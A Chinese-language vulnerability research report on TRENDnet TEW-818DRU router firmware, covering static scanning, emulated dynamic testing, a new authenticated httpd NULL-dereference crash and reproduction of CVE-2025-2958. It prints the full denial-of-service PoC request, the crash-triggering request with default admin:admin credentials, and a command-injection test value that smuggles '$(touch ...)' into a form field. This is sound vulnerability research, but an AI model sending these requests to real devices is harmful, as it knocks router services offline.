# TRENDnet TEW-818DRU 1.0.14.6：全量静态 → 动态测试与新崩溃候选

日期：2026-12-31
目标：TRENDnet TEW-818DRU，firmware **1.0.14.6**（Jun 7 2018）
二进制：`/usr/sbin/httpd`，ARM32 little-endian，SHA-256 `42d202b6e9a31d115190a60f061459dcb21f73a6b1ebdfbf1040f2a3f46932d4`
证据目录：[docs/evidence/2026-12-31-tew818-fulltest](evidence/2026-12-31-tew818-fulltest)

## 0. 结论摘要

1. **静态全量从头跑通**：`multi_scanner` 181 个 source-sink 候选 → 181/181 full Study 完成，failed=0。
   - 修复前基线：`keep=0`、`dynamic_queue=0`（unresolved 90 / demoted 47 / review 42 / filtered 2）。
   - 修复后最终：`keep=4`、`dynamic_queue=6`（unresolved 90 / demoted 53 / review 27 / filtered 7）。
   - 4 个 keep：`sub_13FA4`、`sub_38A20`、`sub_3BFE0`、`sub_3C334`。
2. **动态阶段跑通并实际测试 13 个候选**：stage=`dynamic_done`，13 records，positive=1（`sub_3FF50`），15 条动态链中 `dynamic_crash=1`、`dynamic_no_crash=13`、`dynamic_unverified=1`。
3. **发现 1 个新的崩溃候选（需进一步确认/报厂商）**：
   - 端点：`POST /restartWPSAutoPIN.cgi`
   - 触发条件：**已认证**（HTTP Basic `admin:admin`，来自固件自己的 NVRAM 默认值）但请求缺少 `WPSTimeout` 参数；
   - 结果：`httpd` 子进程 **SIGSEGV**、服务死亡（`qemu: uncaught target signal 11 (Segmentation fault)`）；
   - 根因：`sub_3FF50` 调用 `sub_ADFC()` 取 `WPSTimeout` 后未判空，`sub_3FAE8(a1)` 直接 `strlen(a1)`；缺参时 `a1=NULL`，触发 NULL 指针解引用（CWE-476 候选）；
   - **不是命令注入**：正确字段 `WPSTimeout=1` 时走 `atoi` + `sprintf("...%d...")` + `system`，不崩溃；命令内容为数字格式；
   - **不是 CVE-2025-2958**：公开 CVE 是未认证的阻塞型 DoS（手工复现为连接挂起，无 SIGSEGV）；本候选需要登录态，端点和机制均不同，目前不在 NVD 中。
4. **CVE 核对**：NVD 针对 TEW-818DRU 1.0.14.6 只返回 **CVE-2025-2958**（未认证 LAN DoS，CWE-404，CVSS 4.0 7.1）。已下载并手工复现其 90 字节 PoC：首个连接保持时第二个连接超时，关闭首个连接后服务恢复；它不等同于本次发现的 SIGSEGV 候选。
5. **口径限制**：本次动态是 **runtime-assisted**（NVRAM shim、dummy 网卡、默认口令认证）；没有 TEW818 人工 truth 集，因此不计算 recall/precision；新崩溃候选尚不是已分配 CVE。

## 1. 目标与资产

- 固件：TRENDnet TEW-818DRU v1.0.14.6，rootfs 来自 `rootfs.sqfs`（6.1 MB）。
- 关键二进制：`usr/sbin/httpd`，409,640 bytes，SHA-256 见上。
- 架构：ARM32 EABI5（ARMv5），uClibc，缺 `/dev/nvram` 内核驱动。
- 初始静态资产：只有 1 个历史 unresolved report；没有现成 full-static，也没有 TEW818 truth 集。
- multi_scanner：source-sink **181**，auth-logic 760 扫描 / 570 反编译 / 0 hit，credentials **12** 条 review 候选，dynamic_scenarios 无匹配 profile。

## 2. 静态全量

### 2.1 基线与修复后

| 指标 | 修复前基线（v1） | 最终（v2 + 修正） |
|---|---:|---:|
| reports | 181/181 | 181/181 |
| failed | 0 | 0 |
| unresolved | 90 | 90 |
| demoted | 47 | 53 |
| review | 42 | 27 |
| filtered | 2 | 7 |
| **keep** | **0** | **4** |
| **dynamic_queue** | **0** | **6** |

基线与最终摘要：
- [baseline-v1-summary.json](evidence/2026-12-31-tew818-fulltest/baseline-v1-summary.json)
- [final-static-summary.json](evidence/2026-12-31-tew818-fulltest/final-static-summary.json)

### 2.2 静态工具修复（通用，非 TEW818 特判）

1. **ELF 多段 VA 空间读取**：`mango/rules/entry_chain.py::_image_bytes`
   - 问题：TEW818 的 ELF 有两个 PT_LOAD，code 在 file 0x0→VA 0x8000，data 在 file 0x5f000→VA 0x6f000；原实现按 `base+filesize` 读，漏掉数据段末端的路由表，`table_handlers()` 返回 0。
   - 修复：按 ELF program header 计算完整 VA span；TEW818 `table_handlers` 从 **0 → 46**。
2. **ARM32 路由调用者追踪**：`mango/analysis/route_callers.py`
   - 原 `calling_sites` 只支持 MIPS；新增 ARM32 `BL/B` 控制流遍历（跟随条件分支、在有界函数范围停止、避免把相邻 helper 的调用误记）。
   - 新增有界多跳调用图搜索（默认 3 跳），支持 handler → helper → sink 的端点归因。
3. **Study 接入 handler→helper 端点映射与页面数据表路由**：
   - `mango/tools/study_pipeline.py::endpoints` 增加 `route_callers.calling_routes`（使用 IDA 函数边界）和 `entry_chain.endpoint_hints`（如 `vlan.asp` → `sub_3CBA0` → `sub_3C334`，`lan.asp` → `sub_3BFE0`）。
   - `mango/rules/entry_chain.py::endpoint_hints` 新增：从页面 handler 数据表提取具体路由，跳过通配路由。
4. **stripped 哈希查询型 request getter 识别**：`mango/analysis/source_catalog.py`
   - TEW818 `sub_ADFC` 用 `hsearch_r` 从全局哈希表取参数值，IDA 伪 C 丢失字段名实参；原实现无法识别。
   - 新增 `hsearch_r/hsearch` + 全局表引用 + `return *(... + 4)` 形状的弱 getter 规则；TEW818 `sub_ADFC` 被识别为 `request_getter`。
5. **格式字符串字面量不参与变量匹配**：`mango/rules/rule_gate.py::_contains`
   - 问题：`"retry %d\n"` 中的 `%d` 被当成变量 `d`，导致 `sub_2ADAC` 的 `printf` 链误判为 keep。
   - 修复：匹配变量前屏蔽字符串字面量；`sub_2ADAC` 从 keep 修正为 demoted（`via-not-in-sink-args`）。

### 2.3 最终 keep 与端点

| 函数 | 地址 | 引擎 | keep 链数 | dynamic queue | 主要端点（路由调用者/页面数据表） |
|---|---|---|---:|---:|---|
| `sub_13FA4` | `0x13fa4` | statement | 8 | 1 | `/apply.cgi`, `/runWPS.cgi`, `/uapply.cgi` |
| `sub_38A20` | `0x38a20` | statement | 38 | 2 | `/apply.cgi`, `/setWMM.cgi`, `/setStaAdvance.cgi`, `/setWirelessBasic.cgi`, `/runWPS.cgi`, `/uapply.cgi` |
| `sub_3BFE0` | `0x3bfe0` | statement | 4 | 1 | `/lan.asp` |
| `sub_3C334` | `0x3c334` | statement | 8 | 2 | `/vlan.asp` |

说明：
- `sub_13FA4`/`sub_38A20`/`sub_3C334` 均通过 handler→helper 路径获得端点；`sub_3BFE0` 是 `/lan.asp` 页面数据表 handler。
- `sub_2ADAC` 曾是误报 keep，修复 `rule_gate` 后已降级，不进入动态。
- 静态 keep 只是候选，不是漏洞结论；静态链的 source_param 仍然缺失（IDA 伪 C 丢失 `sub_ADFC` 的字段名实参），是后续工具缺口。

## 3. 动态前准备与 runtime assistance

### 3.1 fresh LLM discovery

- 使用真实模型 `deepseek/deepseek-v4.1-flash`（commandcode.ai，host DPAPI key，host 直连 + `NO_PROXY=*`）进行 fresh staged discovery。
- 过程修复：
  1. composer 初版把 HTTP POST 只放在 `probe`，而 `probe` 不执行；修改 `mango/dynamic/adapter_composer.py` prompt，明确可执行 HTTP 请求必须在 `actions`。
  2. fact extraction 因 reasoning 用尽 700/1400 token 截断（`finish_reason=length`）；配置 `staged_facts_max_tokens=8000` 后成功。
- 成功产出 proposal：`mango_http_reachability_bootstrap`，启动 `/sbin/rc`，等待 `/var/run/httpd.pid`，`POST /autoLang.cgi`，`warnings=[]`。
- **但该 proposal 未直接 accepted**：TEW818 的 `/sbin/rc` 依赖 `/dev/nvram` 且会配置网络；qemu-user 下无 NVRAM 驱动，直接运行会失败且可能干扰 VM 网络。

### 3.2 运行时适配（TEW818 实测）

为解决 qemu-user 下的 NVRAM 缺失，做了如下**运行时辅助**：

1. 从固件自身 `usr/lib/libshared.so` 的 `router_defaults` 记录表（12 字节/条，527 条）解析出 **522 个真实默认键值**，包括：
   - `lan_ipaddr=192.168.10.1`
   - `lan_netmask=255.255.255.0`
   - `http_lanport=80`
   - `http_username=admin`、`http_passwd=admin`
2. 编写 Tenda/Broadcom `nvram_*`/`bcm_nvram_*` flat-file 兼容 shim（[nvram_compat_shim.c](evidence/2026-12-31-tew818-fulltest/nvram_compat_shim.c)），读取 `/etc/nvram_defaults.txt`，运行时覆盖写 `/dev/nvram`。
   - 关键兼容点：旧版 uClibc 只支持 SysV hash，shim 必须用 `-Wl,--hash-style=sysv` 编译；否则出现 `can't resolve symbol 'nvram_get'`。
3. 在 VM 的 TEW818 运行副本 rootfs 中：
   - 将 shim 安装为 `/usr/lib/libnvram.so`（保留 `libnvram.so.orig` 作为原始文件）；
   - 放置 `/lib/libnvram_shim.so` 与 `/etc/nvram_defaults.txt`；
   - 创建 `br0` dummy 接口 `192.168.10.1/24`；
   - 直接启动 `/usr/sbin/httpd`（不运行 `/sbin/rc`），避免 rc 修改网络/防火墙。
4. 使用固件默认 `admin:admin` 做 HTTP Basic 认证；`GET /login.cgi?langSelection=en`、`GET /lan.asp` 和 `POST /apply.cgi` 均返回 HTTP 200。未认证请求会被 httpd 以空响应拒绝。

最终动态使用的 accepted adapter：[tew818-accepted-adapter.json](evidence/2026-12-31-tew818-fulltest/tew818-accepted-adapter.json)。

> 口径：这是 **runtime-assisted** 运行，不是 strict/runtime-independent。动态执行阶段本身 0 次 LLM 调用（`chat=unexpected_chat`），fresh discovery 发生在此前；运行时适配为确定性/人工修复。

## 4. 动态结果

### 4.1 总览

- 动态候选：13 个（4 个 static keep + 9 个 review candidate；review 候选在存在可映射端点和非配置源时进入动态队列）。
- 记录数：13
- 链总数：15
  - `dynamic_crash`: **1**
  - `dynamic_no_crash`: 13
  - `dynamic_unverified`: 1
  - `dynamic_confirmed`: 0
- positive functions：**`sub_3FF50`**
- coverage feedback：planned 12（跳过 1 个已 positive），attempted 12，positive 0，errors=[]。
- service restarts：2 次（`sub_3FF50` 崩溃后重启以继续 `sub_40034`；`sub_4AFD8` unverified/阻塞后重启以继续 `sub_B1F4`）。
- 总耗时：371.5 s。

### 4.2 逐候选结果

| 文件夹 | 函数 | 静态决定 | 动态端点 | 动态结果 |
|---|---|---|---|---|
| `13fa4` | `sub_13FA4` | keep | `/apply.cgi` | no_positive / 1 no-crash |
| `1a330` | `sub_1A330` | review | `/getMyMAC.cgi` | no_positive / 1 no-crash |
| `38a20` | `sub_38A20` | keep | `/apply.cgi` | no_positive / 2 no-crash |
| `3b300` | `sub_3B300` | review | `/apply.cgi` | no_positive / 1 no-crash |
| `3bfe0` | `sub_3BFE0` | keep | `/lan.asp` | no_positive / 1 no-crash |
| `3c334` | `sub_3C334` | keep | `/vlan.asp` | no_positive / 2 no-crash |
| `3fca4` | `sub_3FCA4` | review | `/unmountUsbDev.cgi` | no_positive / 1 no-crash |
| **`3ff50`** | **`sub_3FF50`** | **review** | **`/restartWPSAutoPIN.cgi`** | **positive / 1 dynamic_crash (SIGSEGV)** |
| `40034` | `sub_40034` | review | `/setWMM.cgi` | no_positive / 1 no-crash |
| `49434` | `sub_49434` | review | `/updateLinkStatus.cgi` | no_positive / 1 no-crash |
| `4a5a8` | `sub_4A5A8` | review | `/setNTP.cgi` | no_positive / 1 no-crash |
| `4afd8` | `sub_4AFD8` | review | `/updateSiteSurvey.cgi` | no_positive / 1 **unverified**（无 HTTP 响应） |
| `b1f4` | `sub_B1F4` | review | `/setLanguage.cgi` | no_positive / 1 no-crash |

完整结果：
- [dynamic-result.json](evidence/2026-12-31-tew818-fulltest/dynamic-result.json)
- [dynamic-summary.json](evidence/2026-12-31-tew818-fulltest/dynamic-summary.json)
- [dynamic-fulltest.log](evidence/2026-12-31-tew818-fulltest/dynamic-fulltest.log)
- 逐候选动态/覆盖 JSON 打包：[dynamic-artifacts.tar.gz](evidence/2026-12-31-tew818-fulltest/dynamic-artifacts.tar.gz)

### 4.3 动态工具修复

本轮动态过程中发现并修复了以下通用问题：

1. **无 HTTP 响应不应算 `dynamic_no_crash`**：`mango/dynamic/dynamic_rules.py`
   - 未认证的 payload 请求全部 `http_status=null, resp_len=0`，原逻辑仍记为 no-crash。
   - 修复：显式携带 HTTP 结果、且无 status/无响应体的 `no-crash` 行，在链级降为 `dynamic_unverified` 并添加 note。
2. **错误页重打保留认证头**：`mango/dynamic/dynamic_runner.py`
   - `retry_on_error` 构造的 `req2` 原来只带 Host/Content-Type/Content-Length/Connection，丢掉 `Authorization`；导致 `3FCA4`/`4A5A8` 重试未认证。
   - 修复：从首条请求复制 headers 后再覆盖必要字段；修复后 `3FCA4`/`4A5A8` 均正常返回 200/no-crash。
3. **unverified 后主动重启服务**：`mango/dynamic/new_firmware_runner.py`
   - 原逻辑只在 crash 或 TCP 不可达时重启；`updateSiteSurvey.cgi` 会让 httpd 阻塞但端口仍监听，污染后续 `b1f4` 对照。
   - 修复：在上一条记录存在 `dynamic_unverified` 时也重启，并在原因中标注“possible blocked service”；修复后 `b1f4` 在干净服务上得到 no-crash。
4. **adapter composer 执行语义**：`mango/dynamic/adapter_composer.py`
   - 真实执行的 HTTP 请求必须出现在 `actions`，不能只写在 `probe`。

## 5. 新崩溃候选：`sub_3FF50` / `POST /restartWPSAutoPIN.cgi`

### 5.1 动态发现

最终动态记录：

- 端点：`/restartWPSAutoPIN.cgi`
- 静态链：chain 3，source `sub_ADFC`，sink `system`，`source_param=input`（兜底字段）
- 请求：`POST /restartWPSAutoPIN.cgi`，已认证（Basic `admin:admin`），body `input=x%27%24%28touch+m5b1d62efb5%29%27`
- 结果：`status=crash`，`child_crash=true`，`child_signal=SIGSEGV`，连接断开，0.8–1.0 s；服务随后被重启。
- 命令 marker `m5b1d62efb5` **未生成**，所以本结果不是命令执行（exec-confirmed）。

### 5.2 手工对照矩阵

脚本：[tew818_crash_probe.py](evidence/2026-12-31-tew818-fulltest/tew818_crash_probe.py)
数据：[crash-probe-matrix.json](evidence/2026-12-31-tew818-fulltest/crash-probe-matrix.json)

| 案例 | 请求 | 结果 |
|---|---|---|
| A | 认证 `POST /restartWPSAutoPIN.cgi` body `WPSTimeout=1` | HTTP 200，**不崩溃**；日志可见 `killall um_autopind` / `sh: can't open /dev/null`，证明 handler 执行了 `system`；后续 `/lan.asp` 正常 |
| B | 认证 `POST` body `input=1`（缺 `WPSTimeout`） | 空响应，`ConnectionRefusedError`，qemu `uncaught target signal 11 (Segmentation fault)` |
| C | 认证 `POST` 空 body | 返回 301 页面后进程死亡，`ConnectionRefusedError`，qemu SIGSEGV |
| D | 认证 `GET /restartWPSAutoPIN.cgi?WPSTimeout=1` | 301 后进程死亡，qemu SIGSEGV（GET 查询未满足该 handler 的参数字段） |
| E | 认证 `GET /restartWPSAutoPIN.cgi` | 301 后进程死亡，qemu SIGSEGV |
| F | 未认证 `POST` body `input=1` | 空响应，**不崩溃**，服务正常（拒绝未认证） |
| G | 未认证 `POST` 空 body | 返回页面，**不崩溃**，服务正常 |
| H | 未认证 `POST` body `WPSTimeout=1` | 空响应，**不崩溃**，服务正常 |

结论：**认证 + 缺少 `WPSTimeout`** 是触发条件；提供正确字段后不崩溃。不是命令注入，也不是单纯未认证请求。

### 5.3 根因（静态反编译）

`sub_3FF50`（`0x3ff50`）反编译核心：

```c
v3 = (const char *)sub_ADFC();           // 真实字段由反汇编确认为 "WPSTimeout"
if ( sub_3FAE8(v3) )
{
    v4 = atoi(v3);
    sprintf(v6, "killall um_autopind; um_autopind %d &", v4);
    system(v6);
    sub_E450(a2, "/network/sta_network.asp");
}
return sub_AECC(0u);
```

反汇编在 `0x3ff98` 为 `LDR R0, =aWpstimeout`（字符串 `WPSTimeout`），随后 `BL sub_ADFC`。

`sub_3FAE8`（`0x3fae8`）第一行即：

```c
v2 = strlen(a1);
v3 = malloc(v2 + 1);
...
```

没有 `if (!a1)` 保护。`sub_ADFC` 在字段缺失时返回 `NULL`，因此 `strlen(NULL)` 直接触发 SIGSEGV。

- 分类：**CWE-476 NULL Pointer Dereference / 认证后 DoS**
- 所需权限：HTTP Basic 认证（本次使用固件默认 `admin:admin`）；未认证请求不会到达 handler。
- 影响：`httpd` 崩溃，服务中断；不是命令执行，也未发现内存破坏写入证据。
- 边界：如果设备管理员口令已修改，则攻击者需要有效凭据；这是“认证后崩溃/DoS”候选，不是未认证 RCE。**建议继续在真实设备验证并联系厂商，再考虑 CVE 申请。**

## 6. CVE 核对

### 6.1 NVD 结果

NVD API keyword 查询：
- `TEW-818`：1 条
- `TEW-818DRU`：1 条
- `TEW818` / `818DRU`：0 条

唯一结果：**CVE-2025-2958**
- 产品：TRENDnet TEW-818DRU firmware **1.0.14.6**
- 受影响组件：`/usr/sbin/httpd` HTTP Request Handler
- 影响：Denial of Service（CVSS 4.0 7.1，AV:A，CWE-404）
- 公开 exploit 参考：Google Doc / Google Drive（已通过代理获取）
- 描述：特定伪造请求可使 httpd 持久阻塞、无法处理新请求；需要局域网内攻击。

NVD 原始数据：[nvd-TEW_818DRU.json](evidence/2026-12-31-tew818-fulltest/nvd-TEW_818DRU.json)
公开披露文本：[cve-2025-2958-doc.txt](evidence/2026-12-31-tew818-fulltest/cve-2025-2958-doc.txt)
原始 90 字节 PoC：[cve-2025-2958-poc.bin](evidence/2026-12-31-tew818-fulltest/cve-2025-2958-poc.bin)

### 6.2 已知 CVE PoC 的手工复现

PoC 原文（90 字节）：

```text
GET /b000000000000000.00000000 
Host:
Content-Length:
User-Agent:
0
0
Referer:
0
0
0
0
0
0
```

手工测试：
1. 发送该 PoC 并保持首个连接不关闭；
2. 第二个 `GET /login.asp` 连接超时（无响应）；
3. 关闭首个连接后，第三个 `GET /login.asp` 返回 HTTP 200。

即：**已知 CVE 表现为单线程 httpd 被阻塞/挂起，连接关闭后可恢复；没有观察到进程 SIGSEGV 或退出。** 这与 `sub_3FF50` 候选的“已认证 + 缺 `WPSTimeout` → 进程 SIGSEGV 死亡”在请求路径、认证要求、机制和后果上均不同。

### 6.3 本次测试与 CVE 的关系

- `sub_3FF50` 崩溃候选**不在 NVD 的 TEW-818DRU 结果中**；它不是把 CVE-2025-2958 重复计数。
- 动态工具没有自动命中 CVE-2025-2958 的 PoC；该 PoC 是另外手工做 CVE 对照验证的。
- 未发现其他 TEW-818DRU 的公开 CVE；keyword 搜索可能有覆盖边界（例如其他产品名/固件版本分支），但至少在此 NVD 查询口径下只有 CVE-2025-2958。
- 没有将新崩溃候选宣称为已确认新 CVE；需真实设备复现、厂商确认和 CVE 流程。

## 7. 剩余缺口与观察

1. **静态 source_param 恢复不足**：ARM32 stripped 函数 `sub_ADFC` 的真实字段名在 IDA 伪 C 中丢失；本轮动态大多用兜底字段 `input`。`sub_3FF50` 的正确字段 `WPSTimeout` 是通过反汇编人工确认的。后续应给 `source_catalog`/`poc_build` 增加 ARM32 callsite 字段参数恢复（读取 `LDR R0, =literal`），否则动态 payload 难以精确命中原始 sink 参数。
2. **`sub_4AFD8` / `/updateSiteSurvey.cgi` 的持久阻塞**：已认证 `POST input=AAAA` 后 30s 内服务持续无响应，进程存活，关闭连接也不恢复；随后由 runner 重启服务。它可能是站点扫描功能的正常阻塞行为，也可能是另一个 DoS 候选；目前无根因证据，保持 `dynamic_unverified`，不计入 positive。
3. **TEW818 truth 缺失**：没有人工确认的 TEW818 函数级 truth 集，所以没有 recall/precision；只有“静态队列 + 动态 verdict + CVE 对照”。
4. **runtime-assisted 边界**：NVRAM shim、dummy 网卡、默认口令认证均为运行时辅助；不构成严格运行时独立或通用固件泛化证明。
5. **未做 LLM AutoRepairLoop 全自动重放**：fresh discovery 使用了真实模型；NVRAM/启动修复由确定性脚本和手工验证完成，动态最终运行 0 次模型调用。

## 8. 复现入口与证据

证据目录：[docs/evidence/2026-12-31-tew818-fulltest](evidence/2026-12-31-tew818-fulltest)

关键文件：
- 静态摘要：[final-static-summary.json](evidence/2026-12-31-tew818-fulltest/final-static-summary.json)
- 181 份静态 reports（report.json 打包）：[tew818-reports.tar.gz](evidence/2026-12-31-tew818-fulltest/tew818-reports.tar.gz)
- keep 与 crash/unverified 相关报告副本：[keep-reports/](evidence/2026-12-31-tew818-fulltest/keep-reports)
- 动态结果：[dynamic-result.json](evidence/2026-12-31-tew818-fulltest/dynamic-result.json)
- 动态逐候选 JSON 包：[dynamic-artifacts.tar.gz](evidence/2026-12-31-tew818-fulltest/dynamic-artifacts.tar.gz)
- 手工崩溃矩阵：[crash-probe-matrix.json](evidence/2026-12-31-tew818-fulltest/crash-probe-matrix.json)
- 运行时脚本：[tew818_final_fulltest.py](evidence/2026-12-31-tew818-fulltest/tew818_final_fulltest.py)、[tew818_crash_probe.py](evidence/2026-12-31-tew818-fulltest/tew818_crash_probe.py)
- NVRAM shim 与默认值：[nvram_compat_shim.c](evidence/2026-12-31-tew818-fulltest/nvram_compat_shim.c)、[nvram_defaults.txt](evidence/2026-12-31-tew818-fulltest/nvram_defaults.txt)
- accepted adapter：[tew818-accepted-adapter.json](evidence/2026-12-31-tew818-fulltest/tew818-accepted-adapter.json)

本轮修复的代码文件：
- `mango/rules/entry_chain.py`
- `mango/analysis/route_callers.py`
- `mango/analysis/source_catalog.py`
- `mango/rules/rule_gate.py`
- `mango/tools/study_pipeline.py`
- `mango/dynamic/dynamic_rules.py`
- `mango/dynamic/dynamic_runner.py`
- `mango/dynamic/new_firmware_runner.py`
- `mango/dynamic/adapter_composer.py`
- 对应测试：`tests/test_entry_chain.py`、`tests/test_route_callers.py`、`tests/test_source_catalog.py`、`tests/test_keep.py`、`tests/test_dynamic.py`

测试结果：全量单元测试 **925 tests，OK（skipped=10）**，记录见 [full-test-suite.log](evidence/2026-12-31-tew818-fulltest/full-test-suite.log)。
